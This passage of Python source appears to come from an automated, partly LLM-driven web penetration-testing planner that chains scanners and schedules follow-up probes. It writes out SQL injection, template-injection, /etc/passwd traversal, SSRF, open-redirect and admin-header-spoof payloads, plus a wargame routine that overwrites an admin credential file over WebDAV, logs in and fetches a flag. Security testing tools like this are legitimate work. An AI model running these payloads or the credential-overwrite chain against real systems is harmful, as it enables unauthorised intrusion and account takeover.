                            "json": {"query": "{ __schema { queryType { name } } }"},
                        },
                    )
                    scheduled += 1
                    continue
                if any(token in lowered for token in ("login", "signin")) and "next=" not in lowered:
                    _push_http(
                        next_steps,
                        endpoint,
                        {
                            "method": "GET",
                            "url": endpoint,
                            "params": {"next": "https://example.com/sage-open-redirect"},
                        },
                    )
                    scheduled += 1
                    continue
                if "sqli" in lowered:
                    _push_http(
                        next_steps,
                        endpoint,
                        {
                            "method": "GET",
                            "url": endpoint,
                            "params": {"q": "' OR '1'='1", "id": "1'"},
                        },
                    )
                    scheduled += 1
                    continue
                if "ssti" in lowered:
                    _push_http(
                        next_steps,
                        endpoint,
                        {
                            "method": "GET",
                            "url": endpoint,
                            "params": {"name": "{{7*7}}", "q": "{{7*7}}"},
                        },
                    )
                    scheduled += 1
                    continue
                if "lfi" in lowered:
                    _push_http(
                        next_steps,
                        endpoint,
                        {
                            "method": "GET",
                            "url": endpoint,
                            "params": {"file": "../../../../etc/passwd"},
                        },
                    )
                    scheduled += 1
                    continue
                if "ssrf" in lowered:
                    _push_http(
                        next_steps,
                        endpoint,
                        {
                            "method": "GET",
                            "url": endpoint,
                            "params": {"url": "http://127.0.0.1:80"},
                        },
                    )
                    scheduled += 1
                    continue
                if any(token in lowered for token in ("command", "cmd")):
                    matched_form = next(
                        (
                            form for form in forms
                            if self._canonical_endpoint(str(form.get("action", ""))) == self._canonical_endpoint(endpoint)
                            and "host" in [str(field).lower() for field in form.get("fields", []) if isinstance(field, str)]
                        ),
                        None,
                    )
                    if matched_form is not None:
                        _push_form(
                            next_steps,
                            endpoint,
                            {
                                "source_url": str(matched_form.get("source_url", endpoint)),
                                "action": endpoint,
                                "method": str(matched_form.get("method", "POST")).upper(),
                                "fields": {"host": "127.0.0.1"},
                            },
                        )
                        scheduled += 1
                    continue
                if "api/docs" in lowered and ("wargame" in tags or profile == "exploit"):
                    _push_http(
                        next_steps,
                        endpoint,
                        {
                            "method": "GET",
                            "url": endpoint,
                            "headers": {"X-User": "admin"},
                        },
                    )
                    scheduled += 1
                    continue
                for request_payload in validation_requests_for_endpoint(endpoint, web_target, profile=profile):
                    if scheduled >= limit:
                        break
                    _push_http(next_steps, endpoint, request_payload)
                    scheduled += 1

        def _source_directed_webdav_followups(next_steps: list[dict]) -> None:
            if "wargame" not in tags and profile != "exploit":
                return
            source_hints = kg_values_by_type.get("source_hint", [])
            credential_hints = kg_values_by_type.get("credential", [])
            dav_paths = [
                value.split(":", 1)[1]
                for value in source_hints
                if value.startswith("webdav_enabled:")
            ]
            if not dav_paths:
                return
            admin_hash_records = [
                value
                for value in credential_hints
                if value.startswith("sha256:admin:")
            ]
            if not admin_hash_records:
                return
            dav_path = dav_paths[0] or "/"
            if not dav_path.startswith("/"):
                dav_path = "/" + dav_path
            new_password = "SageWargame!2026"
            new_hash = hashlib.sha256(new_password.encode("utf-8")).hexdigest()
            overwrite_path = urljoin(web_target.rstrip("/") + "/", dav_path.strip("/") + "/admin.json")
            login_url = urljoin(web_target.rstrip("/") + "/", "login.php")
            _push_http(
                next_steps,
                web_target,
                {
                    "sequence": [
                        {
                            "method": "PUT",
                            "url": overwrite_path,
                            "headers": {"Content-Type": "application/json"},
                            "data": json.dumps({"id": "admin", "password": new_hash}, ensure_ascii=True),
                        },
                        {
                            "method": "POST",
                            "url": login_url,
                            "data": {"username": "admin", "password": new_password},
                        },
                        {
                            "method": "GET",
                            "path": "/flag.php",
                            "params": {"_sage_auth_probe": "1"},
                        },
                    ]
                },
            )
            return

        def _privileged_document_followups(next_steps: list[dict]) -> None:
            if "wargame" not in tags and profile != "exploit":
                return
            ids: list[str] = []
            for item in observations:
                if str(item.get("type", "")) != "exposure":
                    continue
                value = str(item.get("value", "") or "")
                if not value.startswith("privileged_document_id:"):
                    continue
                doc_id = value.split(":", 1)[1].strip()
                if doc_id and doc_id not in ids:
                    ids.append(doc_id)
            for doc_id in ids[:3]:
                _push_http(
                    next_steps,
                    web_target,
                    {
                        "method": "GET",
                        "path": f"/doc/{doc_id}",
                        "headers": {
                            "X-User": "admin",
                            "Referer": urljoin(web_target.rstrip("/") + "/", "share"),
                        },
                    },
                )

        def _step_signature(step_item: dict) -> str:
            tool_name = str(step_item.get("tool", ""))
            target_name = str(step_item.get("target", ""))
            params_value = step_item.get("params", {})
            if tool_name == "http_request" and isinstance(params_value, dict):
                method = str(params_value.get("method", "GET")).upper()
                url = str(params_value.get("url", "") or "").strip()
                path = str(params_value.get("path", "") or "").strip()
                if not url and path:
                    if path.startswith(("http://", "https://")):
                        url = path
                    else:
                        url = urljoin(target_name.rstrip("/") + "/", path.lstrip("/"))
                if url:
                    parsed = urlparse(url)
                    canonical_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path or '/'}"
                    signature_payload = {
                        "method": method,
                        "url": canonical_url,
                        "headers": params_value.get("headers", {}),
                        "params": params_value.get("params", {}),
                        "data": params_value.get("data", {}),
                        "json": params_value.get("json", {}),
                    }
                    try:
                        params_text = json.dumps(signature_payload, sort_keys=True, ensure_ascii=True)
                    except TypeError:
                        params_text = str(signature_payload)
                    return f"{tool_name}|{params_text}"
            if tool_name == "browser_visit" and isinstance(params_value, dict):
                url = str(params_value.get("url", "") or "").strip()
                path = str(params_value.get("path", "") or "").strip()
                if not url and path:
                    url = urljoin(target_name.rstrip("/") + "/", path.lstrip("/"))
                if url:
                    parsed = urlparse(url)
                    canonical_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path or '/'}"
                    return f"{tool_name}|{canonical_url}"
            try:
                params_text = json.dumps(params_value, sort_keys=True, ensure_ascii=True)
            except TypeError:
                params_text = str(params_value)
            return f"{tool_name}|{target_name}|{params_text}"

        def _merge_steps(primary: list[dict], secondary: list[dict], limit: int = 8) -> list[dict]:
            merged: list[dict] = []
            seen: set[str] = set()
            for item in [*primary, *secondary]:
                signature = _step_signature(item)
                if signature in seen:
                    continue
                seen.add(signature)
                merged.append(item)
                if len(merged) >= limit:
                    break
            return merged

        def _push(next_steps: list[dict], tool_name: str, target: str, params: dict | None = None) -> None:
            if tool_name in completed or tool_name in pending:
                return
            rendered_step = self._render_step(tool_name, target, params)
            rendered_step["planner_source"] = "heuristic"
            rendered_step["planner_rationale"] = f"follow-up after {tool} exit={exit_code} based on observations: {sorted(obs_types)}"
            next_steps.append(rendered_step)
            pending.add(tool_name)

        def _heuristic_budget_remaining(next_steps: list[dict], tool_names: set[str], limit: int) -> bool:
            used = sum(1 for item in next_steps if str(item.get("tool", "")) in tool_names)
            return used < limit

        def _push_http(next_steps: list[dict], target: str, request_payload: dict) -> None:
            if not _heuristic_budget_remaining(next_steps, {"http_request", "form_submit"}, limit=http_budget_limit):
                return
            signature_payload = dict(request_payload)
            if str(signature_payload.get("method", "GET")).upper() == "GET" and signature_payload.get("url"):
                signature_payload["url"] = self._canonical_endpoint(str(signature_payload.get("url", "")))
            signature = json.dumps({"tool": "http_request", "target": self._canonical_endpoint(target), "request": signature_payload}, sort_keys=True, ensure_ascii=True)
            pending_signature = f"http_request:{signature}"
            if pending_signature in pending:
                return
            rendered_step = self._render_http_request_step(
                    request_payload=request_payload,
                    target=target,
                    host_target=host,
                    web_target=web_target,
                )
            rendered_step["planner_source"] = "heuristic"
            rendered_step["planner_rationale"] = f"structured HTTP follow-up after {tool} exit={exit_code}"
            rendered_signature = _step_signature(rendered_step)
            if rendered_signature in completed or rendered_signature in pending:
                return
            next_steps.append(rendered_step)
            pending.add(pending_signature)
            pending.add(rendered_signature)

        def _push_mcp(next_steps: list[dict], target: str, method_name: str, params: dict[str, Any] | None = None) -> None:
            signature = json.dumps(
                {"tool": "mcp_probe", "target": target, "method": method_name, "params": params or {}},
                sort_keys=True,
                ensure_ascii=True,
            )
            pending_signature = f"mcp_probe:{signature}"
            if pending_signature in pending:
                return
            rendered_step = self._render_mcp_probe_step(target=target, method=method_name, params=params)
            rendered_step["planner_source"] = "heuristic"
            rendered_step["planner_rationale"] = f"MCP follow-up after {tool} exit={exit_code}"
            next_steps.append(rendered_step)
            pending.add(pending_signature)

        def _extract_mcp_call_candidates() -> list[dict[str, Any]]:
            candidates: list[dict[str, Any]] = []
            for item in observations:
                if str(item.get("type", "")) != "service":
                    continue
                value = str(item.get("value", ""))
                prefix = "tool_call_candidate:"
                if not value.startswith(prefix):
                    continue
                raw = value[len(prefix) :]
                parsed = self._safe_json_structure(raw)
                if isinstance(parsed, dict):
                    candidates.append(parsed)
            return candidates

        def _push_form(next_steps: list[dict], target: str, request_payload: dict) -> None:
            if not _heuristic_budget_remaining(next_steps, {"http_request", "form_submit"}, limit=http_budget_limit):
                return
            signature = json.dumps({"tool": "form_submit", "target": target, "request": request_payload}, sort_keys=True, ensure_ascii=True)
            pending_signature = f"form_submit:{signature}"
            if pending_signature in pending:
                return
            rendered_step = self._render_form_submit_step(
                    request_payload=request_payload,
                    target=target,
                    host_target=host,
                    web_target=web_target,
                )
            rendered_step["planner_source"] = "heuristic"
            rendered_step["planner_rationale"] = f"form re-submission follow-up after {tool} exit={exit_code}"
            rendered_signature = _step_signature(rendered_step)
            if rendered_signature in completed or rendered_signature in pending:
                return
            next_steps.append(rendered_step)
            pending.add(pending_signature)
            pending.add(rendered_signature)

        def _push_browser(next_steps: list[dict], target: str, request_payload: dict) -> None:
            if not _heuristic_budget_remaining(next_steps, {"browser_visit"}, limit=1):
                return
            browser_url = str(request_payload.get("url", "") or target)
            signature_payload = {"url": self._canonical_endpoint(browser_url)}
            signature = json.dumps({"tool": "browser_visit", "target": self._canonical_endpoint(target), "request": signature_payload}, sort_keys=True, ensure_ascii=True)
            pending_signature = f"browser_visit:{signature}"
            if pending_signature in pending:
                return
            rendered_step = self._render_browser_visit_step(
                    request_payload={"url": browser_url},
                    target=target,
                    host_target=host,
                    web_target=web_target,
                )
            rendered_step["planner_source"] = "heuristic"
            rendered_step["planner_rationale"] = f"browser rendering follow-up after {tool} exit={exit_code}"
            rendered_signature = _step_signature(rendered_step)
            if rendered_signature in completed or rendered_signature in pending:
                return
            next_steps.append(rendered_step)
            pending.add(pending_signature)
            pending.add(rendered_signature)

        target_for_llm = str(step.get("target", "")) or web_target
        current_step_url = self._step_url(step)
        llm_suggested = self._llm_agent_next_steps(
            target=target_for_llm,
            step=step,
            result=result,
            observations=observations,
            completed_tools=completed,
            pending_tools=pending,
            profile=profile,
            scan_mode=scan_mode,
            instruction=instruction,
            force=force,
            kg=kg,
        )

        if exit_code == 0:
            next_steps: list[dict] = []

            if tool == "subfinder":
                _push(next_steps, "naabu", host)
                _push(next_steps, "httpx", web_target)
            elif tool == "naabu":
                if "port" in obs_types:
                    _push(next_steps, "httpx", web_target)
                if any("443" in str(item.get("value", "")) for item in observations):
                    _push(next_steps, "testssl", host)
            elif tool == "httpx":
                if "service" in obs_types or "endpoint" in obs_types:
                    _push(next_steps, "whatweb", web_target)
                    _push(next_steps, "katana", web_target)
                    _push(next_steps, "http_request", web_target, {"method": "GET", "path": "/"})
                if scan_mode in {"balanced", "deep"} and ("api" in tags):
                    _push(next_steps, "inql", web_target)
                    _push(next_steps, "clairvoyance", web_target)
                if "mcp" in tags:
                    _push_mcp(next_steps, web_target, "initialize")
            elif tool == "http_request":
                endpoints = self._extract_endpoints(observations)
                forms = []
                for item in observations:
                    if str(item.get("type", "")) != "form":
                        continue
                    parsed_form = self._safe_json_structure(item.get("value", ""))
                    if isinstance(parsed_form, dict):
                        forms.append(parsed_form)
                _source_directed_webdav_followups(next_steps)
                _privileged_document_followups(next_steps)
                _endpoint_followups(next_steps, endpoints, limit=1)
                _endpoint_validation_followups(next_steps, endpoints, forms, limit=4 if scan_mode == "deep" or profile == "exploit" else 2)
                if active_validation:
                    for endpoint in endpoints[:5]:
                        if not _same_origin(endpoint):
                            continue
                        for rationale, payload in self._query_payload_variants(endpoint, tags=tags, instruction=instruction)[:2]:
                            _push_http(
                                next_steps,
                                endpoint,
                                {
                                    "method": "GET",
                                    "url": endpoint,
                                    "params": payload,
                                },
                            )
                            if not _heuristic_budget_remaining(next_steps, {"http_request", "form_submit"}, limit=http_budget_limit):
                                break
                if "endpoint" in obs_types and scan_mode in {"balanced", "deep"}:
                    _push(next_steps, "katana", web_target)
                    if any(self._endpoint_priority(endpoint)[0] <= -4 for endpoint in endpoints):
                        _push(next_steps, "ffuf", web_target)
                if self._should_schedule_browser(observations, scan_mode, tags) and (
                    "form" in obs_types
                    or "auth_surface" in obs_types
                    or any("graphql" in endpoint.lower() for endpoint in endpoints[:2])
                ):
                    _push_browser(next_steps, current_step_url or web_target, {"url": current_step_url or web_target})
                if "parameter" in obs_types and "xss" in tags:
                    _push(next_steps, "dalfox", web_target)
                if "parameter" in obs_types and "sqli" in tags and profile in {"normal", "exploit"}:
                    _push(next_steps, "sqlmap", web_target)
                if "api_finding" in obs_types:
                    graphql_targets = [endpoint for endpoint in endpoints if "graphql" in endpoint.lower()]
                    for endpoint in graphql_targets[:2]:
                        _push_http(
                            next_steps,
                            endpoint,
                            {
                                "method": "POST",
                                "url": endpoint,
                                "headers": {"Content-Type": "application/json"},
                                "json": {"query": "{ __schema { queryType { name } } }"},
                            },
                        )
                    _push(next_steps, "inql", web_target)
                    _push(next_steps, "clairvoyance", web_target)
                if "auth_surface" in obs_types:
                    auth_targets = [endpoint for endpoint in endpoints if any(token in endpoint.lower() for token in ("login", "signin", "auth"))]
                    for endpoint in auth_targets[:2]:
                        _push_http(next_steps, endpoint, {"method": "GET", "url": endpoint})
                if "wargame" in tags and (
                    "valid_credentials_found" in obs_values
                    or any(value.startswith("login_success:") for value in obs_values)
                ):
                    for path in self._wargame_probe_paths()[:3]:
                        _push_http(next_steps, web_target, {"method": "GET", "path": path, "params": {"_sage_auth_probe": "1"}})
                for form in forms[:3]:
                    fields = [str(field) for field in form.get("fields", []) if isinstance(field, str)]
                    action = str(form.get("action", "") or web_target)
                    method = str(form.get("method", "GET")).upper()
                    if active_validation:
                        for rationale, payload in self._form_payload_variants(form, tags=tags, instruction=instruction)[:3]:
                            _push_form(
                                next_steps,
                                action,
                                {
                                    "source_url": str(form.get("source_url", web_target)),
                                    "action": action,
                                    "method": method,
                                    "fields": payload,
                                },
                            )
                            if not _heuristic_budget_remaining(next_steps, {"http_request", "form_submit"}, limit=http_budget_limit):
                                break
                    low_fields = [field.lower() for field in fields]
                    if any(name in low_fields for name in ("q", "query", "search", "id")):
                        submit_fields: dict[str, str] = {}
                        for field in fields:
                            lowered = field.lower()
                            if lowered in {"q", "query", "search"}:
                                submit_fields[field] = "<sage-test>"
                            elif lowered == "id":
                                submit_fields[field] = "1"
                        if submit_fields:
                            _push_form(
                                next_steps,
                                action,
                                {
                                    "source_url": str(form.get("source_url", web_target)),
                                    "action": action,
                                    "method": method,
                                    "fields": submit_fields,
                                },
                            )
                if "reflection" in obs_types and "xss" in tags:
                    reflected = next((str(item.get("value", "")) for item in observations if str(item.get("type", "")) == "reflection"), "")
                    if reflected:
                        _push_http(
                            next_steps,
                            web_target,
                            {"method": "GET", "path": "/", "params": {"q": reflected}},
                        )
            elif tool == "mcp_probe":
                capability_values = {
                    str(item.get("value", ""))
                    for item in observations
                    if str(item.get("type", "")) == "capability"
                }
                exposure_values = {
                    str(item.get("value", ""))
                    for item in observations
                    if str(item.get("type", "")) == "exposure"
                }
                if "mcp_tools" in capability_values:
                    _push_mcp(next_steps, web_target, "tools/list")
                if "mcp_resources" in capability_values:
                    _push_mcp(next_steps, web_target, "resources/list")
                if "mcp_prompts" in capability_values:
                    _push_mcp(next_steps, web_target, "prompts/list")
                for candidate in _extract_mcp_call_candidates()[:3]:
                    tool_name = str(candidate.get("name", "")).strip()
                    arguments = candidate.get("arguments", {})
                    if tool_name and isinstance(arguments, dict):
                        _push_mcp(
                            next_steps,
                            web_target,
                            "tools/call",
                            {"name": tool_name, "arguments": arguments},
                        )
                if any(value.startswith("dangerous_tool:") for value in exposure_values):
                    _push(next_steps, "whatweb", web_target)
                    _push(next_steps, "http_request", web_target, {"method": "GET", "path": "/"})
                if "exposure" in obs_types and scan_mode in {"balanced", "deep"}:
                    _push(next_steps, "katana", web_target)
            elif tool == "form_submit":
                if "wargame" in tags and (
                    "valid_credentials_found" in obs_values
                    or any(value.startswith("login_success:") for value in obs_values)
                ):
                    for path in self._wargame_probe_paths()[:3]:
                        _push_http(next_steps, web_target, {"method": "GET", "path": path, "params": {"_sage_auth_probe": "1"}})
                if "reflection" in obs_types and "xss" in tags:
                    _push(next_steps, "dalfox", web_target)
                if "parameter" in obs_types and "sqli" in tags and profile in {"normal", "exploit"}:
                    _push(next_steps, "sqlmap", web_target)
            elif tool == "browser_visit":
                endpoints = self._extract_endpoints(observations)
                if "endpoint" in obs_types and scan_mode in {"balanced", "deep"}:
                    _push(next_steps, "katana", web_target)
                _endpoint_followups(next_steps, endpoints, limit=1 if scan_mode == "quick" else 2)
                if "form" in obs_types:
                    _push_form(
                        next_steps,
                        current_step_url or web_target,
                        {
                            "source_url": current_step_url or web_target,
                            "form_index": 0,
                            "fields": {"q": "<sage-browser>"},
                        },
                    )
            elif tool == "whatweb":
                _push(next_steps, "katana", web_target)
                if "service" in obs_types:
                    _push(next_steps, "ffuf", web_target)
            elif tool == "katana":
                endpoints = self._extract_endpoints(observations)
                if "endpoint" in obs_types:
                    _endpoint_followups(next_steps, endpoints, limit=2 if scan_mode == "quick" else 4)
                    if scan_mode in {"balanced", "deep"} and any(self._endpoint_priority(endpoint)[0] <= -4 for endpoint in endpoints):
                        _push(next_steps, "ffuf", web_target)
                    _push(next_steps, "linkfinder", web_target)
            elif tool == "linkfinder":
                endpoints = self._extract_endpoints(observations)
                if "endpoint" in obs_types:
                    _endpoint_followups(next_steps, endpoints, limit=2 if scan_mode == "quick" else 4)
                    if scan_mode != "quick" or "xss" in tags:
                        _push(next_steps, "dalfox", web_target)
                    if scan_mode == "deep":
                        _push(next_steps, "tplmap", web_target)
            elif tool == "ffuf":
                endpoints = self._extract_endpoints(observations)
                if "endpoint" in obs_types:
                    _endpoint_followups(next_steps, endpoints, limit=2 if scan_mode == "quick" else 4)
                    if scan_mode != "quick" or "xss" in tags:
                        _push(next_steps, "dalfox", web_target)
                    if scan_mode == "deep":
                        _push(next_steps, "tplmap", web_target)
            elif tool == "dalfox":
                if any(str(item.get("value", "")).lower() == "xss" for item in observations):
                    _push(next_steps, "xsstrike", web_target)
                if "sqli" in tags and profile in {"normal", "exploit"} and scan_mode != "quick":
                    _push(next_steps, "sqlmap", web_target)
            elif tool == "tplmap":
                if profile in {"normal", "exploit"}:
                    _push(next_steps, "sqlmap", web_target)

            if tool in {"httpx", "whatweb", "katana", "ffuf"}:
                _push(next_steps, "testssl", host)
            if llm_suggested:
                return llm_suggested
            return next_steps

        retry_count = self._retry_count.get(tool, 0)
        if retry_count >= self.max_retries_per_tool:
            return []
        self._retry_count[tool] = retry_count + 1

        target = step.get("target")
        params = step.get("params", {})
        next_steps: list[dict] = []
        tools_manifest = load_tools_manifest()
        for fallback_tool in self._fallback_tools.get(tool, []):
            if fallback_tool in completed or fallback_tool in pending:
                continue
            if not self._allow_tool(fallback_tool, profile=profile, force=force, tools_manifest=tools_manifest):
                continue
            next_steps.append({"tool": fallback_tool, "target": target, "params": dict(params), "time_based": True})
            pending.add(fallback_tool)
        if str(target).startswith("http://") or str(target).startswith("https://"):
            _push_http(
                next_steps,
                str(target),
                {"method": "GET", "url": str(target)},
            )
        elif str(web_target).startswith("http://") or str(web_target).startswith("https://"):
            _push_http(
                next_steps,
                web_target,
                {"method": "GET", "url": web_target},
            )
        if llm_suggested:
            return llm_suggested
        return next_steps
